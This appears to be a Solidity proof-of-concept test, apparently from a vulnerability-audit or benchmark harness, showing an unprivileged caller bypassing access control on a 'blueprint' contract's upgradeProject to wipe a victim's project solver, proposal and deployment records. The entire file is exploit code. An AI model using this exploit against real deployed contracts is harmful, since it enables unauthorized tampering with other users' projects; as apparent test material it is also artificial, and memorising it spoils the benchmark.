// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_90_L04_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA77AC4);
    address internal constant VICTIM = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);

        bytes32 requestID = _setupDeployment();

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solver, bytes32 proposalID, bytes32[] memory depIDs) =
            blueprint.getProjectInfo(projectId);
        assertEq(solver, address(0), "solver not reset");
        assertEq(proposalID, bytes32(0), "proposal not reset");
        assertEq(depIDs.length, 0, "deployment list not reset");

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof");
        assertEq(blueprint.getDeploymentProof(requestID), "proof", "proof not accepted");
    }

    function _setupDeployment() private returns (bytes32 requestID) {
        vm.prank(VICTIM);
        requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "serverURL"
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }
}
